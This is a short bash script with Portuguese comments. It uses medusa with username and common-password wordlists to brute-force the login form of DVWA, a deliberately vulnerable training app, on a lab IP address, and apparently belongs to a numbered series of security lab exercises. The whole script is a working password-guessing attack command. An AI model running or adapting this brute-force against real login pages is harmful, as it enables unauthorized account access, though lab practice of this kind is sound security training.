#!/usr/bin/env bash
# forca bruta no formulario de login do dvwa (nivel low)
# uso: ./03-bruteforce-web-dvwa.sh 192.168.56.101

set -euo pipefail

ALVO="${1:-192.168.56.101}"
USERS="../wordlists/usuarios.txt"
PASS="../wordlists/senhas-comuns.txt"

# ^USER^ e ^PASS^ sao onde o medusa injeta cada combinacao
# DENY-SIGNAL e o texto que o site mostra quando o login falha
medusa -h "$ALVO" -U "$USERS" -P "$PASS" \
  -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed"
